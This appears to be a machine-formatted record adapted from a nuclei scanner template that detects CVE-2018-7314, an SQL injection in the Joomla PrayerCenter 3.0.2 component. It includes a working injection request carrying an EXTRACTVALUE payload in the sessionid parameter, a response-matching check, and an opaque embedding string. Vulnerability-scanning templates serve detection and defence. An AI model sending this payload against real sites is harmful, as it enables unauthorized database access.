# Slot: 8fba3fceb5d7e951
## Domain
security/nuclei/critical

## Invariant
Joomla! Component PrayerCenter 3.0.2 - SQL Injection

## Context
tags: cve, cve2018, joomla, sqli, mlwebtechnologies, vkev, vuln
cwe: CWE-89
provenance: nuclei-templates/http/cves/2018/CVE-2018-7314.yaml

## Actions
- mimic:http_request method=GET paths=["{{BaseURL}}/index.php?option=com_prayercenter&task=confirm&id=1&sessionid=1' AND EXTRACTVALUE(22,CONCAT(0x7e,md5({{num}})))-- X"]

## Gate
- word part=body values=['{{md5(num)}}'] cond=or

## Embedding
7PDv+Sb6AQEA/Qr7E/4LAPgA+/sD/wvv8Qn89fnUDfH08vYM8/8ABwoH5Qj37AIDDgMK7QAQE+0LEP0Q/g7QE/UAAuPvAPYC/x4MAP7/9wzyCQj09wr1Fhv//e8a+O8G/fzqf/IE7/YQAgnhBQQDBw3p9/YXBfr9AfMMChAC+R4JDwwU9PkDA/79Ffjt7AXs9hvvC/H2ByPyGvEPDQr++wbp8y8F2+8PCwYAGPL3Av3/FgsN/v32Hfj65/oF+OT38QIP9vX+DuIqBfUP6/AK7v3/9hkM++gS8BoUEvwP75IP/O/p9AAFAgIEHPPk/QIE7ej6/AP58A0ILxT6+hUS+d0G+fAK/hT8DwTfFfX+ARL4/gL2IRX89Pz8Cxz5Au76/BT+HfrpIfkCFw7x8AsN//z+Bv8N+QIT7v/07Pr+7q4BCxD6Afvl5/kICQADAA4M8AMA/BIsHuoF/gUKDOv/GwUm/voC+e/uJAUSB/AG6wn2EwsABAQOEPL0/QD8DAfr

## Metadata
- source: marked
- severity: critical
